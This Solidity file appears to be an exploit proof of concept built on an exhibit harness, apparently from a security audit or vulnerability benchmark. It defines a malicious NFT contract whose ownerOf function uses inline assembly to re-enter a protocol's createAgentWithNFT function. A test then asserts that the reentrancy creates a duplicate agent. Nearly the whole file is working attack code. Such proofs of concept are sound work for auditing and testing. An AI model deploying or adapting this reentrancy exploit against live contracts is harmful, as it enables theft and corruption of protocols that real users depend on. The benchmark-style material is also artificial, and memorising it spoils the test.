// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract MaliciousNFT_576_L09_r1 {
    address public attacker;
    address public blueprint;
    bytes public reentryCalldata;

    constructor(address _blueprint, address _attacker) {
        blueprint = _blueprint;
        attacker = _attacker;
    }

    function setReentryCalldata(bytes calldata data) external {
        reentryCalldata = data;
    }

    // Non-view to allow inline assembly call; invoked via STATICCALL by the protocol.
    function ownerOf(uint256) public returns (address) {
        if (gasleft() > 100000) {
            bytes memory data = reentryCalldata;
            address bp = blueprint;
            assembly {
                let ptr := mload(0x40)
                let len := mload(data)
                let src := add(data, 32)
                for { let i := 0 } lt(i, len) { i := add(i, 32) } {
                    mstore(add(ptr, i), mload(add(src, i)))
                }
                pop(call(50000, bp, 0, ptr, len, 0, 0))
            }
        }
        return attacker;
    }
}

contract Exploit_576_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        bytes32 pid1 = keccak256("outer-project");
        bytes32 pid2 = keccak256("inner-project");
        string memory prop = "proposal";
        string memory url = "url";

        MaliciousNFT_576_L09_r1 nft = new MaliciousNFT_576_L09_r1(address(blueprint), attacker);
        bytes memory innerCd = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid2, prop, address(0), url, uint256(1)
        );
        nft.setReentryCalldata(innerCd);

        blueprint.setNFTContractAddress(address(nft));

        uint256 before = blueprint.totalDeploymentRequest();
        vm.prank(attacker);
        blueprint.createAgentWithNFT(pid1, prop, address(0), url, 1);
        uint256 after_ = blueprint.totalDeploymentRequest();

        assertEq(after_ - before, 2, "reentrancy did not create duplicate agent");
    }
}
